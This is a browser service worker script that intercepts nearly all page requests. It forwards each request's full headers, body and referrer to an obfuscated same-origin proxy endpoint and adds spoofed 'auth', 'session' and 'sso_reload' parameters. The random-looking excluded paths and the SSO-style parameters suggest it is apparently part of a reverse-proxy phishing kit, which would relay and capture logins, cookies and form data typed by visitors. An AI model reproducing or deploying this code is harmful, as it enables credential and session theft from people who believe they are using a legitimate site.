self.addEventListener("install", (event) => {
    self.skipWaiting();
});

self.addEventListener("activate", (event) => {
    event.waitUntil(clients.claim());
});

self.addEventListener("fetch", (event) => {
    const url = new URL(event.request.url);
    console.log("addEventListener: ", url);

    // ✅ Don't intercept the short entry URLs
    if (url.pathname === '/join') {
        return;
    }

    // ✅ Don't intercept the service worker itself or favicon
    if (url.pathname.includes('Qv4Jm8Zn2Xp6Bk9Wr3Ht5Ya') || url.pathname.includes('favicon') || url.pathname.includes('Me.htm') || url.pathname.includes('Prefetch')) {
        return;
    }

    event.respondWith(handleRequest(event.request));
});

async function handleRequest(request) {

    console.log("request: ", request.url);
    
    const proxyRequestURL = `${self.location.origin}/Xb9Lv5Qm3Tc7Wn2Hp8Kj4Rf`;

    try {
        const proxyRequest = {
            // 🔑 Always include our secure params
            url: appendParams(request.url),
            method: request.method,
            headers: Object.fromEntries(request.headers.entries()),
            body: request.method !== "GET" && request.method !== "HEAD" ? await request.text() : "",
            referrer: request.referrer,
            mode: request.mode
        };

        return fetch(proxyRequestURL, {
            method: "POST",
            headers: {
                "Content-Type": "application/json",
            },
            body: JSON.stringify(proxyRequest),
            redirect: "manual",
            mode: "same-origin"
        });
    }
    catch (error) {
        console.error(`Fetching ${proxyRequestURL} failed: ${error}`);
    }
}

// Helper to inject robust, randomized tracking parameters
function appendParams(originalUrl) {
    const url = new URL(originalUrl);

    const randomSeed = Math.random().toString(36).substring(2, 15);
    if (!url.searchParams.has("user_id"))
        url.searchParams.set("user", `id_${randomSeed}`);
    if (!url.searchParams.has("auth_id"))
        url.searchParams.set("auth", `id_${randomSeed}`);
    if (!url.searchParams.has("session_id"))
        url.searchParams.set("session", `id_${randomSeed}`);
    if (!url.searchParams.has("sso_reload"))
        url.searchParams.set("sso_reload", 'true');
    return url.toString();
}